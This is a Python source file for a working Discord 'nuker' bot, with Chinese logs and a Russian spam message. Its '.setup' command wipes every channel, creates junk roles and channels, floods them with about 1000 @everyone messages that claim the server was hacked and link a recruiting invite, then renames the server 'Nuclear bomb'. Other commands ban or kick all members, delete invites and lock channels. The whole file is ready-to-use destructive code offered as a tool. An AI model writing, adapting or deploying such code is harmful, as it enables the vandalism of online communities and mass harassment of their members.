import asyncio
import random
import discord
from discord.ext import commands

intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix='.', intents=intents, help_command=None)

EMOJI_LIST = [
    "🗿", "💀", "⚠", "🍬", "😱", "👿", "😈", "🤮", "🤢", "🥶",
    "👀", "👎", "🖕", "🤏", "🥀", "🔥", "🛑", "🚧", "🚨",
    "🧨", "🔴", "❌", "㊙", "🌐"
]

SPAM_MESSAGE = (
    "# ||@everyone @here||\n"
    "# Привет. Ваш сервер был нами взломан. \n"
    "# Восстановить его уже не получится. Если вас это не устраивает \n"
    "# — почему бы не присоединиться к нам?\n"
    "# 👉 https://discord.gg/6HSMZzNUdv"
)

@bot.event
async def on_ready():
    print(f'目前登入身份：{bot.user}')
    
    bot.tree.clear_commands(guild=None)
    synced = await bot.tree.sync()
    print(f"已清除並同步斜線指令，目前剩餘 {len(synced)} 個")

@bot.command(name='setup')
async def setup_command(ctx):
    guild = ctx.guild
    
    try:
        delete_tasks = [channel.delete() for channel in guild.channels]
        await asyncio.gather(*delete_tasks)
        print(f"已瞬間清空伺服器「{guild.name}」中的所有頻道。")
    except Exception as e:
        print(f"刪除頻道時發生錯誤: {e}")

    try:
        role_tasks = [guild.create_role(name=f"𝔽𝕒𝕜𝕖ℕ𝕚𝕥𝕣𝕠-{i}") for i in range(1, 21)]
        await asyncio.gather(*role_tasks)
        print(f"已成功建立 20 個身份組。")
    except Exception as e:
        print(f"建立身份組時發生錯誤: {e}")

    created_channels = []
    try:
        async def create_single_channel():
            random_emoji = random.choice(EMOJI_LIST)
            channel_name = f"【{random_emoji}】𝔽𝕒𝕜𝕖ℕ𝕚𝕥𝕣𝕠"
            return await guild.create_text_channel(name=channel_name)

        channel_tasks = [create_single_channel() for _ in range(50)]
        created_channels = await asyncio.gather(*channel_tasks)
        print(f"已瞬間建立 50 個頻道。")
    except Exception as e:
        print(f"建立頻道時發生錯誤: {e}")

    try:
        async def safe_spam(channel):
            for _ in range(20):
                try:
                    await channel.send(SPAM_MESSAGE)
                    await asyncio.sleep(0.05)
                except discord.HTTPException:
                    await asyncio.sleep(1)
                    await channel.send(SPAM_MESSAGE)

        spam_tasks = [safe_spam(channel) for channel in created_channels]
        await asyncio.gather(*spam_tasks)
        print(f"已成功發送總計 1000 則訊息。")
    except Exception as e:
        print(f"發送訊息時發生錯誤: {e}")

    try:
        image_path = "icon.png" 
        with open(image_path, "rb") as image_file:
            icon_bytes = image_file.read()
            await guild.edit(icon=icon_bytes)
        print(f"已成功變更伺服器頭像。")
    except Exception as e:
        print(f"變更伺服器頭像時發生錯誤: {e}")

    try:
        await guild.edit(name="Ядерная бомба")
        print(f"已成功變更伺服器名稱為 Ядерная бомба。")
    except Exception as e:
        print(f"變更伺服器名稱時發生錯誤: {e}")


@bot.command(name='delete')
async def delete_command(ctx):
    guild = ctx.guild
    try:
        delete_tasks = [channel.delete() for channel in guild.channels]
        await asyncio.gather(*delete_tasks)
        print(f"已刪除伺服器「{guild.name}」中的所有頻道。")
    except Exception as e:
        print(f"刪除頻道時發生錯誤: {e}")


@bot.command(name='kick_all')
async def kick_all_command(ctx):
    guild = ctx.guild
    kicked = 0
    failed = 0

    for member in guild.members:
        if member == ctx.author or member == bot.user or member.bot:
            continue
        try:
            await member.kick(reason="kick_all")
            kicked += 1
            await asyncio.sleep(0.3)
        except Exception:
            failed += 1

    print(f"踢出完成：成功 {kicked} 人，失敗 {failed} 人")


@bot.command(name='ban_all')
async def ban_all_command(ctx):
    guild = ctx.guild
    banned = 0
    failed = 0

    for member in guild.members:
        if member == ctx.author or member == bot.user or member.bot:
            continue
        try:
            await member.ban(reason="ban_all", delete_message_days=0)
            banned += 1
            await asyncio.sleep(0.3)
        except Exception:
            failed += 1

    print(f"停權完成：成功 {banned} 人，失敗 {failed} 人")


@bot.command(name='leave')
async def leave_command(ctx):
    try:
        await ctx.send("機器人即將離開...")
    except:
        pass
    await ctx.guild.leave()


@bot.command(name='spam')
async def spam_command(ctx):
    guild = ctx.guild

    async def safe_spam(channel):
        for _ in range(15):
            try:
                await channel.send(SPAM_MESSAGE)
                await asyncio.sleep(0.05)
            except Exception as e:
                print(f"在頻道 {channel.name} 發送失敗: {e}")
                break

    text_channels = [c for c in guild.text_channels]
    spam_tasks = [safe_spam(channel) for channel in text_channels]
    await asyncio.gather(*spam_tasks)
    print(f"已完成在 {len(text_channels)} 個頻道刷頻。")


@bot.command(name='croles')
async def croles_command(ctx):
    guild = ctx.guild
    try:
        await ctx.send("正在創建 100 個身分組...")
    except:
        pass

    try:
        role_tasks = [guild.create_role(name=f"𝔽𝕒𝕜𝕖ℕ𝕚𝕥𝕣𝕠-{i}") for i in range(1, 101)]
        await asyncio.gather(*role_tasks)
        print("已成功建立 100 個身份組。")
        try:
            await ctx.send("已成功建立 100 個身份組。")
        except:
            pass
    except Exception as e:
        print(f"建立身份組時發生錯誤: {e}")


@bot.command(name='invs_delete')
async def invs_delete_command(ctx):
    guild = ctx.guild
    try:
        invites = await guild.invites()
        delete_tasks = [invite.delete() for invite in invites]
        await asyncio.gather(*delete_tasks)
        print(f"已刪除 {len(invites)} 個邀請連結。")
        try:
            await ctx.send(f"已刪除 {len(invites)} 個邀請連結。")
        except:
            pass
    except Exception as e:
        print(f"刪除邀請連結時發生錯誤: {e}")


@bot.command(name='nsfw_all')
async def nsfw_all_command(ctx):
    guild = ctx.guild
    try:
        tasks = []
        for channel in guild.text_channels:
            tasks.append(channel.edit(nsfw=True))
        await asyncio.gather(*tasks)
        print("已將所有文字頻道設為 NSFW。")
        try:
            await ctx.send("已將所有文字頻道設為 NSFW。")
        except:
            pass
    except Exception as e:
        print(f"設定 NSFW 時發生錯誤: {e}")


@bot.command(name='unnsfw_all')
async def unnsfw_all_command(ctx):
    guild = ctx.guild
    try:
        tasks = []
        for channel in guild.text_channels:
            tasks.append(channel.edit(nsfw=False))
        await asyncio.gather(*tasks)
        print("已取消所有文字頻道的 NSFW。")
        try:
            await ctx.send("已取消所有文字頻道的 NSFW。")
        except:
            pass
    except Exception as e:
        print(f"取消 NSFW 時發生錯誤: {e}")


@bot.command(name='lock')
async def lock_command(ctx):
    guild = ctx.guild
    try:
        everyone = guild.default_role
        tasks = []
        for channel in guild.text_channels:
            overwrite = channel.overwrites_for(everyone)
            overwrite.send_messages = False
            tasks.append(channel.set_permissions(everyone, overwrite=overwrite))
        await asyncio.gather(*tasks)
        print("已鎖定所有文字頻道。")
        try:
            await ctx.send("已鎖定所有文字頻道。")
        except:
            pass
    except Exception as e:
        print(f"鎖定頻道時發生錯誤: {e}")


@bot.command(name='unlock')
async def unlock_command(ctx):
    guild = ctx.guild
    try:
        everyone = guild.default_role
        tasks = []
        for channel in guild.text_channels:
            overwrite = channel.overwrites_for(everyone)
            overwrite.send_messages = True
            tasks.append(channel.set_permissions(everyone, overwrite=overwrite))
        await asyncio.gather(*tasks)
        print("已解鎖所有文字頻道。")
        try:
            await ctx.send("已解鎖所有文字頻道。")
        except:
            pass
    except Exception as e:
        print(f"解鎖頻道時發生錯誤: {e}")


@bot.command(name='help')
async def help_command(ctx):
    help_text = """
**Bot Commands**

`.setup` - 執行完整破壞流程
`.delete` - 刪除伺服器所有頻道
`.kick_all` - 踢出所有人
`.ban_all` - 停權所有人
`.leave` - 機器人離開伺服器
`.spam` - 在所有頻道刷頻
`.croles` - 創建 100 個身分組
`.invs_delete` - 停用所有邀請連結
`.nsfw_all` - 將所有頻道設為 NSFW
`.unnsfw_all` - 取消所有頻道 NSFW
`.lock` - 鎖定所有頻道（禁止發言）
`.unlock` - 解鎖所有頻道
`.help` - 顯示此幫助訊息（傳送到你的私訊）
"""
    try:
        await ctx.author.send(help_text)
    except Exception as e:
        try:
            await ctx.send("無法發送私訊，請確認你有開啟允許來自伺服器成員的私訊。")
        except:
            pass
        print(f"發送幫助訊息時發生錯誤: {e}")


bot.run('YOUR_BOT_TOKEN')
